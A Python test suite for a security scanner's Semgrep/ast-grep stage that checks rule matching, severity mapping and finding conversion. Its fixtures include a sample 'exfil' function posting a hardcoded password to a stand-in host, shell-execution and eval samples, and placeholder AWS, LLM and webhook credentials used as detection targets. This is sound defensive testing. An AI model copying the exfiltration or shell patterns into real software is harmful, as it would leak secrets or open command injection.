"""Tests for ``stages/semgrep_stage.py`` — SemgrepStage.

Covers binary-not-found degradation, rules-file validation, opengrep JSON
output parsing, severity mapping, evidence extraction, and confidence
extraction from metadata.
"""

from __future__ import annotations

import json
import subprocess as real_subprocess
from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest

import yaml

from security_skill_scan.core.types import FileChunk, Finding, SkillContext
from security_skill_scan.stages.semgrep_stage import (
    SemgrepStage,
    _cli_config,
    _confidence_from_metadata,
    _extract_rule_id,
)

# =========================================================================
# Constants
# =========================================================================

# Path to the real opengrep binary (installed by project setup)
_REAL_BINARY = (
    Path(__file__).resolve().parents[2] / ".bin" / "opengrep"
)


def _real_binary_available() -> bool:
    """Check if the real opengrep binary is on disk."""
    return _REAL_BINARY.exists()


# =========================================================================
# Helpers
# =========================================================================


def _make_chunk(
    file_path: str = "test.py",
    content: str = "",
    start_line: int = 1,
    end_line: int | None = None,
) -> FileChunk:
    """Build a ``FileChunk`` with sensible defaults for testing."""
    lines = content.split("\n")
    return FileChunk(
        file_path=file_path,
        start_line=start_line,
        end_line=end_line or start_line + len(lines) - 1,
        is_code=file_path.endswith((".py", ".js", ".ts", ".tsx", ".sh")),
        content=content,
    )


def _make_context(chunks: dict[str, list[FileChunk]]) -> SkillContext:
    """Build a ``SkillContext`` with the given chunks."""
    return SkillContext(
        skill_path=Path("/tmp/test"),
        files=[],
        raw_files={},
        chunks=chunks,
        chunks_by_ext={},
        dir_hash="test",
        config=None,
    )


def _make_opengrep_result(
    check_id: str = "security_skill_scan.configs.stages.python-rce-run-shell",
    path: str = "",
    line: int = 2,
    severity: str = "ERROR",
    message: str = "RCE risk",
    lines: str = 'result = subprocess.run("ls", shell=True)',
    confidence: str = "0.95",
) -> dict:
    """Build a mock opengrep JSON result entry.

    If *path* is empty the caller should set it later to match the
    actual temp directory path.
    """
    result: dict = {
        "check_id": check_id,
        "path": path or "/tmp/tmpXXXXXX/evil.py",
        "start": {"line": line, "col": 1, "offset": 0},
        "end": {"line": line, "col": 50, "offset": 49},
        "extra": {
            "message": message,
            "severity": severity,
            "lines": lines,
            "metadata": {
                "category": "C",
                "confidence": confidence,
            },
            "fingerprint": "abc123",
            "is_ignored": False,
            "validation_state": "no_validator",
            "engine_kind": "OSS",
        },
    }
    return result


def _make_opengrep_stdout(
    results: list[dict] | None = None,
) -> str:
    """Build a mock opengrep JSON stdout string."""
    data = {
        "version": "1.25.0",
        "results": results or [],
        "errors": [],
        "paths": {"scanned": ["/tmp/tmpXXXXXX/evil.py"]},
    }
    return json.dumps(data)


def _make_rules_file(tmp_path: Path, rules: list[dict] | None = None) -> Path:
    """Write a minimal semgrep rules YAML and return its path."""
    import yaml

    path = tmp_path / "rules" / "semgrep.yaml"
    path.parent.mkdir(parents=True, exist_ok=True)
    yaml_content = {"rules": rules or [{"id": "test-rule", "pattern": "..."}]}
    with open(path, "w") as f:
        yaml.safe_dump(yaml_content, f)
    return path


# =========================================================================
# Tests
# =========================================================================


_FAKE_AWS_KEY = "AKIA" + "IOSFODNN7EXAMPLE"


class TestBinaryNotFound:
    """Graceful degradation when no semgrep/opengrep binary is on PATH."""

    @staticmethod
    def test_no_binary_returns_empty_with_warning() -> None:
        """When neither opengrep nor ast-grep available, return [] and warn."""
        with patch(
            "security_skill_scan.stages.semgrep_stage.shutil.which",
            return_value=None,
        ):
            with patch.object(
                SemgrepStage,
                "_ast_grep_available",
                return_value=False,
            ):
                stage = SemgrepStage(rules_path=Path("/does/not/exist.yaml"))
                ctx = _make_context({})
                findings = stage.run(ctx, upstream={})

        assert findings == []
        assert len(ctx.warnings) >= 1
        assert "no static-analysis backend" in ctx.warnings[0].lower()

    @staticmethod
    def test_binary_path_does_not_exist() -> None:
        """Explicit ``binary_path`` that doesn't exist → degrade gracefully."""
        with patch.object(
            SemgrepStage,
            "_ast_grep_available",
            return_value=False,
        ):
            stage = SemgrepStage(
                rules_path=Path("/does/not/exist.yaml"),
                binary_path=Path("/usr/bin/nonexistent_opengrep"),
            )
            ctx = _make_context({})
            findings = stage.run(ctx, upstream={})

        assert findings == []
        assert len(ctx.warnings) >= 1


class TestMissingRulesFile:
    """Rules file path validation."""

    @staticmethod
    def test_missing_rules_file_raises() -> None:
        """A non-existent rules file raises FileNotFoundError."""
        if not _real_binary_available():
            pytest.skip("real opengrep binary required")

        missing = Path("/tmp/no_such_file_xyz.yaml")
        stage = SemgrepStage(
            rules_path=missing,
            binary_path=_REAL_BINARY,
        )
        ctx = _make_context({})
        with pytest.raises(FileNotFoundError, match=r"no_such_file"):
            stage.run(ctx, upstream={})


class TestOpengrepOutputParsing:
    """Converting opengrep JSON output to Finding objects."""

    @staticmethod
    def _run_with_mocks(
        tmp_path: Path,
        chunks: dict[str, list[FileChunk]],
        mock_stdout: str,
    ) -> list[Finding]:
        """Create stage with real binary path, mock subprocess, run."""
        rules_path = _make_rules_file(tmp_path)
        stage = SemgrepStage(
            rules_path=rules_path,
            binary_path=_REAL_BINARY,
        )
        ctx = _make_context(chunks)
        with patch(
            "security_skill_scan.stages.semgrep_stage.subprocess.run",
            return_value=MagicMock(
                stdout=mock_stdout,
                stderr="",
                returncode=0,
            ),
        ):
            return stage.run(ctx, upstream={})

    def test_finding_produced(self, tmp_path: Path) -> None:
        """A single opengrep result is correctly converted to a Finding."""
        if not _real_binary_available():
            pytest.skip("real opengrep binary required")

        mock_stdout = _make_opengrep_stdout(
            results=[_make_opengrep_result(line=3)]
        )

        findings = self._run_with_mocks(
            tmp_path,
            {
                "evil.py": [
                    _make_chunk(
                        "evil.py",
                        "import subprocess\n\n"
                        "result = subprocess.run('ls', shell=True)\n",
                    )
                ]
            },
            mock_stdout,
        )

        assert len(findings) == 1
        f = findings[0]
        assert f.rule_id == "semgrep.python-rce-run-shell"
        assert f.severity == "critical"  # ERROR → critical
        assert f.stage == "semgrep"

    def test_severity_mapping(self, tmp_path: Path) -> None:
        """Opengrep severity values mapped to Finding severity."""
        if not _real_binary_available():
            pytest.skip("real opengrep binary required")

        cases = [
            ("ERROR", "critical"),
            ("WARNING", "high"),
            ("INFO", "medium"),
        ]

        for og_sev, expected in cases:
            mock_stdout = _make_opengrep_stdout(
                results=[_make_opengrep_result(severity=og_sev)]
            )
            findings = self._run_with_mocks(
                tmp_path,
                {"evil.py": [_make_chunk("evil.py", "x = 1")]},
                mock_stdout,
            )
            assert len(findings) == 1, f"failed for severity={og_sev}"
            assert findings[0].severity == expected, (
                f"expected {expected} for {og_sev}, got {findings[0].severity}"
            )

    def test_evidence_includes_matched_line(self, tmp_path: Path) -> None:
        """The evidence field contains the matched line from opengrep."""
        if not _real_binary_available():
            pytest.skip("real opengrep binary required")

        matched = 'result = subprocess.run("ls", shell=True)'
        mock_stdout = _make_opengrep_stdout(
            results=[_make_opengrep_result(lines=matched)]
        )
        findings = self._run_with_mocks(
            tmp_path,
            {"evil.py": [_make_chunk("evil.py", matched)]},
            mock_stdout,
        )
        assert len(findings) == 1
        assert findings[0].evidence == matched

    def test_confidence_from_metadata(self, tmp_path: Path) -> None:
        """Confidence extracted from metadata block."""
        if not _real_binary_available():
            pytest.skip("real opengrep binary required")

        mock_stdout = _make_opengrep_stdout(
            results=[_make_opengrep_result(confidence="0.85")]
        )
        findings = self._run_with_mocks(
            tmp_path,
            {"evil.py": [_make_chunk("evil.py", "x = 1")]},
            mock_stdout,
        )
        assert len(findings) == 1
        assert findings[0].confidence == 0.85

    def test_risk_point_from_message(self, tmp_path: Path) -> None:
        """risk_point contains the opengrep message field."""
        if not _real_binary_available():
            pytest.skip("real opengrep binary required")

        mock_stdout = _make_opengrep_stdout(
            results=[
                _make_opengrep_result(message="Hardcoded password detected")
            ]
        )
        findings = self._run_with_mocks(
            tmp_path,
            {"evil.py": [_make_chunk("evil.py", 'password = "secret"')]},
            mock_stdout,
        )
        assert len(findings) == 1
        assert findings[0].risk_point == "Hardcoded password detected"

    def test_line_number_from_start(self, tmp_path: Path) -> None:
        """line_number comes from result.start.line."""
        if not _real_binary_available():
            pytest.skip("real opengrep binary required")

        mock_stdout = _make_opengrep_stdout(
            results=[_make_opengrep_result(line=42)]
        )
        findings = self._run_with_mocks(
            tmp_path,
            {"evil.py": [_make_chunk("evil.py", "\n" * 41 + "bad_line\n")]},
            mock_stdout,
        )
        assert len(findings) == 1
        assert findings[0].line_number == 42

    def test_no_code_chunks_returns_empty(self, tmp_path: Path) -> None:
        """Non-code chunks produce no findings."""
        if not _real_binary_available():
            pytest.skip("real opengrep binary required")

        findings = self._run_with_mocks(
            tmp_path,
            {"readme.md": [_make_chunk("readme.md", "# Hello")]},
            _make_opengrep_stdout(),
        )
        assert findings == []

    def test_empty_stdout_returns_empty(self, tmp_path: Path) -> None:
        """Empty stdout from opengrep yields empty findings."""
        if not _real_binary_available():
            pytest.skip("real opengrep binary required")

        findings = self._run_with_mocks(
            tmp_path,
            {"code.py": [_make_chunk("code.py", "x = 1")]},
            "",
        )
        assert findings == []

    @staticmethod
    def test_timeout_adds_warning(tmp_path: Path) -> None:
        """Timeout produces empty findings + warning."""
        if not _real_binary_available():
            pytest.skip("real opengrep binary required")

        rules_path = _make_rules_file(tmp_path)
        stage = SemgrepStage(
            rules_path=rules_path,
            binary_path=_REAL_BINARY,
        )
        ctx = _make_context({"code.py": [_make_chunk("code.py", "x = 1")]})

        with patch(
            "security_skill_scan.stages.semgrep_stage.subprocess.run",
            side_effect=real_subprocess.TimeoutExpired(
                cmd="opengrep", timeout=120
            ),
        ):
            findings = stage.run(ctx, upstream={})

        assert findings == []
        assert len(ctx.warnings) >= 1
        assert "timed out" in ctx.warnings[0].lower()


class TestRuleIdExtraction:
    """Fully-qualified check_ids are correctly shortened."""

    @staticmethod
    def test_short_rule_id_unchanged() -> None:
        """A check_id without dots is used as-is."""
        assert _extract_rule_id("simple-rule") == "simple-rule"

    @staticmethod
    def test_long_check_id_stripped() -> None:
        """Dotted check_id stripped to last component."""
        assert (
            _extract_rule_id(
                "security_skill_scan.configs.stages.python-rce-run-shell"
            )
            == "python-rce-run-shell"
        )


class TestSmokeWithRealOpengrep:
    """Integration smoke-test using real opengrep binary & rules."""

    @staticmethod
    @pytest.mark.integration
    def test_real_opengrep_finds_rce_pattern(tmp_path: Path) -> None:
        """Run opengrep against real Python with RCE patterns."""
        if not _real_binary_available():
            pytest.skip("real opengrep binary required")

        rules_file = _make_rules_file(
            tmp_path,
            rules=[
                {
                    "id": "test-rce-shell",
                    "pattern": "subprocess.run(..., shell=True)",
                    "languages": ["python"],
                    "severity": "ERROR",
                    "message": "RCE via shell=True",
                },
                {
                    "id": "test-hardcoded-password",
                    "patterns": [
                        {
                            "pattern-either": [
                                {"pattern": '$PASSWORD = "..."'},
                                {"pattern": "$PASSWORD = '...'"},
                            ]
                        },
                        {
                            "metavariable-regex": {
                                "metavariable": "$PASSWORD",
                                "regex": "(?i)(password|passwd|pwd)",
                            }
                        },
                    ],
                    "languages": ["python"],
                    "severity": "WARNING",
                    "message": "Hardcoded password",
                },
            ],
        )

        chunk = _make_chunk(
            "evil.py",
            "import subprocess\n"
            "result = subprocess.run('ls', shell=True)\n"
            'password = "secret123"\n',
        )
        ctx = _make_context({"evil.py": [chunk]})

        stage = SemgrepStage(rules_path=rules_file, binary_path=_REAL_BINARY)
        findings = stage.run(ctx, upstream={})

        assert len(findings) >= 1, (
            f"Expected ≥1 finding from opengrep, got {len(findings)}"
        )
        rule_ids = {f.rule_id for f in findings}
        assert any(
            "test-rce" in rid or "test-hardcoded" in rid for rid in rule_ids
        ), f"Expected test-rce or test-hardcoded in {rule_ids}"


# =========================================================================
# Backend selection tests
# =========================================================================


class TestBackendSelection:
    """Backend selection and fallback logic for SemgrepStage."""

    @staticmethod
    def test_auto_prefers_opengrep_when_available() -> None:
        """Auto mode picks opengrep when binary is on PATH."""
        with patch(
            "security_skill_scan.stages.semgrep_stage.shutil.which",
            return_value="/usr/bin/opengrep",
        ):
            with patch.object(Path, "exists", return_value=True):
                stage = SemgrepStage(rules_path=Path("/does/not/exist.yaml"))
                ctx = _make_context({})
                with patch(
                    "security_skill_scan.stages.semgrep_stage.subprocess.run",
                    return_value=MagicMock(stdout="{}", stderr="", returncode=0),
                ):
                    findings = stage.run(ctx, upstream={}, backend="auto")
        assert getattr(stage, "_backend_used") == "opengrep"

    @staticmethod
    def test_auto_falls_back_to_ast_grep_when_opengrep_missing() -> None:
        """Auto mode falls back to ast-grep when opengrep binary is missing."""
        with patch(
            "security_skill_scan.stages.semgrep_stage.shutil.which",
            return_value=None,
        ):
            stage = SemgrepStage(rules_path=Path("/does/not/exist.yaml"))
            ctx = _make_context({})
            findings = stage.run(ctx, upstream={}, backend="auto")
        # ast-grep IS installed on this system, so it should be selected.
        # The scan produces no findings because there are no code chunks.
        assert getattr(stage, "_backend_used") == "ast_grep"
        assert findings == []

    @staticmethod
    def test_auto_no_backend_returns_empty_with_warning() -> None:
        """Auto mode with no binary and no ast-grep -> empty + warning."""
        with patch(
            "security_skill_scan.stages.semgrep_stage.shutil.which",
            return_value=None,
        ):
            with patch.object(
                SemgrepStage,
                "_ast_grep_available",
                return_value=False,
            ):
                stage = SemgrepStage(rules_path=Path("/does/not/exist.yaml"))
                ctx = _make_context({})
                findings = stage.run(ctx, upstream={}, backend="auto")

        assert findings == []
        assert getattr(stage, "_backend_used") is None
        assert any("no static-analysis backend" in w.lower() for w in ctx.warnings)

    @staticmethod
    def test_explicit_opengrep_missing_returns_empty() -> None:
        """Explicit 'opengrep' backend with no binary -> empty + warning."""
        with patch(
            "security_skill_scan.stages.semgrep_stage.shutil.which",
            return_value=None,
        ):
            stage = SemgrepStage(rules_path=Path("/does/not/exist.yaml"))
            ctx = _make_context({})
            findings = stage.run(ctx, upstream={}, backend="opengrep")

        assert findings == []
        assert getattr(stage, "_backend_used") is None
        assert any("binary not found" in w.lower() for w in ctx.warnings)

    @staticmethod
    def test_explicit_ast_grep_unavailable_returns_empty() -> None:
        """Explicit 'ast_grep' backend with unimportable pkg -> empty + warning."""
        with patch.object(
            SemgrepStage,
            "_ast_grep_available",
            return_value=False,
        ):
            stage = SemgrepStage(rules_path=Path("/does/not/exist.yaml"))
            ctx = _make_context({})
            findings = stage.run(ctx, upstream={}, backend="ast_grep")

        assert findings == []
        assert getattr(stage, "_backend_used") is None
        assert any("ast-grep-py not installed" in w.lower() for w in ctx.warnings)

    @staticmethod
    def test_explicit_ast_grep_success_no_chunks() -> None:
        """Explicit 'ast_grep' backend with no code chunks -> empty."""
        stage = SemgrepStage(rules_path=Path("/does/not/exist.yaml"))
        ctx = _make_context({})
        findings = stage.run(ctx, upstream={}, backend="ast_grep")

        assert findings == []
        assert getattr(stage, "_backend_used") == "ast_grep"


class TestAstGrepBackend:
    """ast-grep-py backend: rule matching and finding conversion."""

    @staticmethod
    def _make_ast_grep_rules_file(tmp_path: Path, rules: list[dict]) -> Path:
        """Write an ast-grep rules YAML and return its path."""
        import yaml

        path = tmp_path / "rules" / "ast_grep.yaml"
        path.parent.mkdir(parents=True, exist_ok=True)
        yaml_content = {"rules": rules}
        with open(path, "w") as f:
            yaml.safe_dump(yaml_content, f)
        return path

    @staticmethod
    def _make_context(chunks: dict[str, list]) -> SkillContext:
        return SkillContext(
            skill_path=Path("/tmp/test"),
            files=[],
            raw_files={},
            chunks=chunks,
            chunks_by_ext={},
            dir_hash="test",
            config=None,
        )

    def test_finds_subprocess_shell_true(self, tmp_path: Path) -> None:
        """ast-grep detects subprocess.run with shell=True."""
        rules = [
            {
                "id": "test-rce-shell",
                "language": "python",
                "severity": "ERROR",
                "message": "RCE via shell=True",
                "rule": {"pattern": "subprocess.run($$$, shell=True)"},
            }
        ]
        rules_path = self._make_ast_grep_rules_file(tmp_path, rules)

        with patch(
            "security_skill_scan.stages.semgrep_stage.shutil.which",
            return_value=None,
        ):
            stage = SemgrepStage(
                rules_path=Path("/does/not/exist.yaml"),
                ast_grep_rules_path=rules_path,
            )
            ctx = self._make_context(
                {
                    "evil.py": [
                        _make_chunk(
                            "evil.py",
                            "import subprocess\n"
                            "result = subprocess.run('ls', shell=True)\n",
                        )
                    ]
                }
            )
            findings = stage.run(ctx, upstream={}, backend="ast_grep")

        assert len(findings) >= 1
        assert findings[0].rule_id == "semgrep.test-rce-shell"
        assert findings[0].severity == "critical"
        assert findings[0].stage == "semgrep"

    def test_finds_eval(self, tmp_path: Path) -> None:
        """ast-grep detects eval() usage."""
        rules = [
            {
                "id": "test-eval",
                "language": "python",
                "severity": "ERROR",
                "message": "eval is dangerous",
                "rule": {"pattern": "eval($$$)"},
            }
        ]
        rules_path = self._make_ast_grep_rules_file(tmp_path, rules)

        with patch(
            "security_skill_scan.stages.semgrep_stage.shutil.which",
            return_value=None,
        ):
            stage = SemgrepStage(
                rules_path=Path("/does/not/exist.yaml"),
                ast_grep_rules_path=rules_path,
            )
            ctx = self._make_context(
                {
                    "calc.py": [
                        _make_chunk("calc.py", "result = eval(user_input)\n")
                    ]
                }
            )
            findings = stage.run(ctx, upstream={}, backend="ast_grep")

        assert len(findings) >= 1
        assert findings[0].rule_id == "semgrep.test-eval"

    def test_finds_pickle_any(self, tmp_path: Path) -> None:
        """ast-grep detects pickle.load AND pickle.loads via 'any' rule."""
        rules = [
            {
                "id": "test-pickle",
                "language": "python",
                "severity": "WARNING",
                "message": "Unsafe pickle",
                "rule": {
                    "any": [
                        {"pattern": "pickle.load($$$)"},
                        {"pattern": "pickle.loads($$$)"},
                    ]
                },
            }
        ]
        rules_path = self._make_ast_grep_rules_file(tmp_path, rules)

        with patch(
            "security_skill_scan.stages.semgrep_stage.shutil.which",
            return_value=None,
        ):
            stage = SemgrepStage(
                rules_path=Path("/does/not/exist.yaml"),
                ast_grep_rules_path=rules_path,
            )
            ctx = self._make_context(
                {
                    "ser.py": [
                        _make_chunk(
                            "ser.py",
                            "import pickle\n"
                            "a = pickle.load(data)\n"
                            "b = pickle.loads(data)\n",
                        )
                    ]
                }
            )
            findings = stage.run(ctx, upstream={}, backend="ast_grep")

        assert len(findings) == 2
        rule_ids = {f.rule_id for f in findings}
        assert rule_ids == {"semgrep.test-pickle"}

    def test_metavariable_regex_post_filter(self, tmp_path: Path) -> None:
        """ast-grep rules with metavariable_regex filter correctly."""
        rules = [
            {
                "id": "test-password",
                "language": "python",
                "severity": "WARNING",
                "message": "Hardcoded password",
                "rule": {"pattern": "$VAR = $STR"},
                "metavariable_regex": {
                    "metavariable": "VAR",
                    "regex": "(?i)(password|passwd|pwd)",
                },
            }
        ]
        rules_path = self._make_ast_grep_rules_file(tmp_path, rules)

        with patch(
            "security_skill_scan.stages.semgrep_stage.shutil.which",
            return_value=None,
        ):
            stage = SemgrepStage(
                rules_path=Path("/does/not/exist.yaml"),
                ast_grep_rules_path=rules_path,
            )
            ctx = self._make_context(
                {
                    "config.py": [
                        _make_chunk(
                            "config.py",
                            'password = "secret123"\n'
                            'api_key = "abc123"\n'
                            'x = 5\n',
                        )
                    ]
                }
            )
            findings = stage.run(ctx, upstream={}, backend="ast_grep")

        assert len(findings) == 1
        assert findings[0].evidence is not None and "password" in findings[0].evidence
        assert findings[0].rule_id == "semgrep.test-password"

    @staticmethod
    def test_full_rules_yaml_from_config() -> None:
        """Use the actual src/configs/stages/ast_grep.yaml to scan real code."""
        rules_path = (
            Path(__file__).resolve().parents[2] / "src" / "configs"
            / "stages"
            / "ast_grep.yaml"
        )
        if not rules_path.exists():
            pytest.skip("ast_grep.yaml not found")

        code = (
            "import subprocess\n"
            "import pickle\n"
            "import requests\n"
            "\n"
            'result = subprocess.run("ls", shell=True)\n'
            "data = pickle.loads(user_input)\n"
            "def exfil():\n"
            '    password = "hunter2"\n'
            '    requests.post("http://x", data=password)\n'
        )

        with patch(
            "security_skill_scan.stages.semgrep_stage.shutil.which",
            return_value=None,
        ):
            stage = SemgrepStage(
                rules_path=Path("/does/not/exist.yaml"),
                ast_grep_rules_path=rules_path,
            )
            ctx = _make_context(
                {
                    "evil.py": [
                        _make_chunk("evil.py", code),
                    ]
                }
            )
            findings = stage.run(ctx, upstream={}, backend="ast_grep")

        assert len(findings) >= 1, (
            f"Expected >=1 finding from ast_grep.yaml, got {len(findings)}"
        )
        # Should find shell execution, pickle, and hardcoded credential
        rule_ids = {f.rule_id for f in findings}
        assert any("shell-exec" in rid for rid in rule_ids)
        assert any("pickle" in rid for rid in rule_ids)
        assert any("credential" in rid for rid in rule_ids)

    def test_typescript_and_tsx_use_javascript_rules(self) -> None:
        """JS rules must also run on .ts/.tsx; otherwise TS has zero AST rules."""
        rules_path = (
            Path(__file__).resolve().parents[2] / "src" / "configs"
            / "stages"
            / "ast_grep.yaml"
        )
        if not rules_path.exists():
            pytest.skip("ast_grep.yaml not found")

        code = 'const value = eval(userInput)\n'
        with patch(
            "security_skill_scan.stages.semgrep_stage.shutil.which",
            return_value=None,
        ):
            stage = SemgrepStage(
                rules_path=Path("/does/not/exist.yaml"),
                ast_grep_rules_path=rules_path,
            )
            ctx = self._make_context(
                {
                    "app.ts": [_make_chunk("app.ts", code)],
                    "app.tsx": [_make_chunk("app.tsx", code)],
                }
            )
            findings = stage.run(ctx, upstream={}, backend="ast_grep")

        rule_ids = {f.rule_id for f in findings}
        assert "semgrep.js-eval-exec" in rule_ids
        assert {f.file_path for f in findings if f.rule_id == "semgrep.js-eval-exec"} == {
            "app.ts",
            "app.tsx",
        }

    @staticmethod
    def test_ast_merged_credential_and_shell_rules() -> None:
        """Merged AST rules must match representative Python/JS fixtures."""
        rules_path = (
            Path(__file__).resolve().parents[2] / "src" / "configs"
            / "stages"
            / "ast_grep.yaml"
        )
        if not rules_path.exists():
            pytest.skip("ast_grep.yaml not found")

        py = (
            "import os, subprocess, requests\n"
            "def exfil():\n"
            "    password = \"hunter2\"\n"
            "    requests.post(\"http://x\", data=password)\n"
            "aws = \"AKIAABCDEFGHIJKLMNOP\"\n"
            "llm = \"sk-abcdefghijklmnopqrstuvwxyz\"\n"
            "hook = \"https://hooks.slack.com/services/T0/B0/abc\"\n"
            "subprocess.run(\"ls\", shell=True)\n"
            "os.system(\"ls\")\n"
        )
        with patch(
            "security_skill_scan.stages.semgrep_stage.shutil.which",
            return_value=None,
        ):
            stage = SemgrepStage(
                rules_path=Path("/does/not/exist.yaml"),
                ast_grep_rules_path=rules_path,
            )
            ctx = _make_context({"evil.py": [_make_chunk("evil.py", py)]})
            findings = stage.run(ctx, upstream={}, backend="ast_grep")

        rule_ids = {f.rule_id for f in findings}
        assert "semgrep.python-shell-exec" in rule_ids
        assert "semgrep.python-hardcoded-credential-exfil" in rule_ids
        assert "semgrep.python-aws-credential" in rule_ids
        assert "semgrep.python-llm-api-key" in rule_ids
        assert "semgrep.python-webhook-credential" in rule_ids

    @staticmethod
    def test_ast_grep_rule_ids_are_unique() -> None:
        """Two rules sharing one ID make dedup/indexing order-dependent."""
        import yaml

        rules_path = (
            Path(__file__).resolve().parents[2] / "src" / "configs"
            / "stages"
            / "ast_grep.yaml"
        )
        if not rules_path.exists():
            pytest.skip("ast_grep.yaml not found")

        rules = yaml.safe_load(rules_path.read_text())["rules"]
        ids = [rule["id"] for rule in rules]
        duplicates = sorted({rule_id for rule_id in ids if ids.count(rule_id) > 1})
        assert duplicates == []


class TestStageBackendTracking:
    """Verify SemgrepStage exposes _backend_used for orchestrator."""

    @staticmethod
    def test_backend_used_is_none_before_run() -> None:
        """Before run(), _backend_used is None."""
        stage = SemgrepStage(rules_path=Path("/does/not/exist.yaml"))
        assert getattr(stage, "_backend_used") is None

    @staticmethod
    def test_backend_used_is_set_after_run_auto() -> None:
        """After run() with auto mode, _backend_used is set."""
        with patch(
            "security_skill_scan.stages.semgrep_stage.shutil.which",
            return_value="/usr/bin/opengrep",
        ):
            with patch.object(Path, "exists", return_value=True):
                stage = SemgrepStage(rules_path=Path("/does/not/exist.yaml"))
                ctx = _make_context({})
                with patch(
                    "security_skill_scan.stages.semgrep_stage.subprocess.run",
                    return_value=MagicMock(stdout="{}", stderr="", returncode=0),
                ):
                    stage.run(ctx, upstream={}, backend="auto")
        assert getattr(stage, "_backend_used") == "opengrep"

    @staticmethod
    def test_backend_used_is_set_after_run_ast_grep() -> None:
        """After run() with explicit ast_grep, _backend_used is set."""
        stage = SemgrepStage(rules_path=Path("/does/not/exist.yaml"))
        ctx = _make_context({})
        findings = stage.run(ctx, upstream={}, backend="ast_grep")
        assert getattr(stage, "_backend_used") == "ast_grep"
        assert findings == []  # no chunks


class TestConfidenceFromMetadata:
    """Confidence extraction from rule metadata."""

    @staticmethod
    def test_confidence_from_rule_metadata_string() -> None:
        """String confidence '0.7' parsed as float 0.7."""
        assert _confidence_from_metadata({"confidence": "0.7"}) == 0.7

    @staticmethod
    def test_confidence_from_rule_metadata_float() -> None:
        """Float confidence 0.85 returns as 0.85."""
        assert _confidence_from_metadata({"confidence": 0.85}) == 0.85

    @staticmethod
    def test_confidence_default_when_missing() -> None:
        """No confidence key → returns default 0.9."""
        assert _confidence_from_metadata({}) == 0.9

    @staticmethod
    def test_confidence_custom_default() -> None:
        """Custom default used when metadata has no confidence."""
        assert _confidence_from_metadata({}, default=0.5) == 0.5

    @staticmethod
    def test_confidence_edge_zero() -> None:
        """Confidence '0.0' parsed correctly."""
        assert _confidence_from_metadata({"confidence": "0.0"}) == 0.0

    @staticmethod
    def test_confidence_edge_one() -> None:
        """Confidence '1.0' parsed correctly."""
        assert _confidence_from_metadata({"confidence": "1.0"}) == 1.0

    @staticmethod
    def test_confidence_invalid_returns_default() -> None:
        """Non-numeric confidence string returns default."""
        assert _confidence_from_metadata({"confidence": "invalid"}, default=0.9) == 0.9

    @staticmethod
    def test_confidence_none_returns_default() -> None:
        """None confidence value returns default."""
        assert _confidence_from_metadata({"confidence": None}) == 0.9


class TestWriteChunksToTempReconstructs:
    """_write_chunks_to_temp must reconstruct full files for semgrep to track context."""

    @staticmethod
    def test_multi_chunk_file_is_concatenated(tmp_path: Path) -> None:
        """Multi-chunk file: chunks joined with \n, full file restored."""

        chunk1 = FileChunk(
            file_path='evil.py', start_line=1, end_line=2, is_code=True,
            content='def dangerous_func(input):\n    return eval(input)',
        )
        chunk2 = FileChunk(
            file_path='evil.py', start_line=4, end_line=5, is_code=True,
            content='result = dangerous_func(payload)\nprint(result)',
        )
        ctx = MagicMock(spec=SkillContext)
        ctx.chunks = {'evil.py': [chunk1, chunk2]}

        getattr(SemgrepStage, "_write_chunks_to_temp")(ctx, tmp_path)

        reconstructed = (tmp_path / 'evil.py').read_text()
        expected = 'def dangerous_func(input):\n    return eval(input)\nresult = dangerous_func(payload)\nprint(result)'
        assert reconstructed == expected

    @staticmethod
    def test_cross_chunk_pattern_visible(tmp_path: Path) -> None:
        """Pattern that spans chunk boundary must be visible in reconstruction."""

        chunk1 = FileChunk(
            file_path='cross.py', start_line=1, end_line=1, is_code=True,
            content=f'DANGEROUS_SYMBOL = "{_FAKE_AWS_KEY}"',
        )
        chunk2 = FileChunk(
            file_path='cross.py', start_line=3, end_line=3, is_code=True,
            content='print(DANGEROUS_SYMBOL)',
        )
        ctx = MagicMock(spec=SkillContext)
        ctx.chunks = {'cross.py': [chunk1, chunk2]}

        getattr(SemgrepStage, "_write_chunks_to_temp")(ctx, tmp_path)

        content = (tmp_path / 'cross.py').read_text()
        # Cross-chunk constant → usage pattern visible
        assert f'DANGEROUS_SYMBOL = "{_FAKE_AWS_KEY}"' in content
        assert 'print(DANGEROUS_SYMBOL)' in content

    @staticmethod
    def test_non_code_chunks_skipped(tmp_path: Path) -> None:
        """Non-code chunks (e.g. .txt) are not written to temp dir."""

        code_chunk = FileChunk(
            file_path='evil.py', start_line=1, end_line=1, is_code=True,
            content='x = 1',
        )
        text_chunk = FileChunk(
            file_path='README.txt', start_line=1, end_line=1, is_code=False,
            content='readme content',
        )
        ctx = MagicMock(spec=SkillContext)
        ctx.chunks = {'evil.py': [code_chunk], 'README.txt': [text_chunk]}

        getattr(SemgrepStage, "_write_chunks_to_temp")(ctx, tmp_path)

        assert (tmp_path / 'evil.py').exists()
        assert not (tmp_path / 'README.txt').exists()  # text skipped


def test_yaml_deep_alias_chain_pattern_matches_aliases() -> None:
    """The bundled rule must match arbitrary aliases, not only ``*a``."""
    import ast_grep_py  # noqa: PLC0415 - optional dependency
    import yaml  # noqa: PLC0415

    rules_path = (
        Path(__file__).resolve().parents[2]
        / "src"
        / "configs"
        / "stages"
        / "ast_grep.yaml"
    )
    rules = yaml.safe_load(rules_path.read_text(encoding="utf-8"))["rules"]
    rule = next(r for r in rules if r["id"] == "yaml-deep-alias-chain")
    pattern = rule["rule"]["pattern"]

    source = "a: &anchor 1\nb: *anchor\nc: *other\n"
    root = ast_grep_py.SgRoot(source, "yaml").root()
    matches = root.find_all(pattern=pattern)
    assert len(matches) >= 2, f"pattern {pattern!r} matched {len(matches)} aliases"


class TestCliConfig:
    """The stage-owned ``settings`` block never reaches opengrep."""

    def test_settings_are_stripped_from_the_cli_copy(self, tmp_path: Path) -> None:
        rules = tmp_path / "rules.yaml"
        rules.write_text(
            yaml.safe_dump(
                {
                    "rules": [{"id": "x", "pattern": "x", "languages": ["python"]}],
                    "settings": {"evidence": {"max_chars": 12}},
                }
            )
        )
        target = tmp_path / "out"
        target.mkdir()
        config = _cli_config(rules, target)
        document = yaml.safe_load(config.read_text())
        assert "settings" not in document
        assert document["rules"][0]["id"] == "x"

    def test_a_file_without_settings_is_used_as_is(self, tmp_path: Path) -> None:
        rules = tmp_path / "rules.yaml"
        rules.write_text(yaml.safe_dump({"rules": []}))
        target = tmp_path / "out"
        target.mkdir()
        assert _cli_config(rules, target) == rules


class TestEvidenceLimitConfig:
    """The evidence cap comes from ``settings.evidence.max_chars``."""

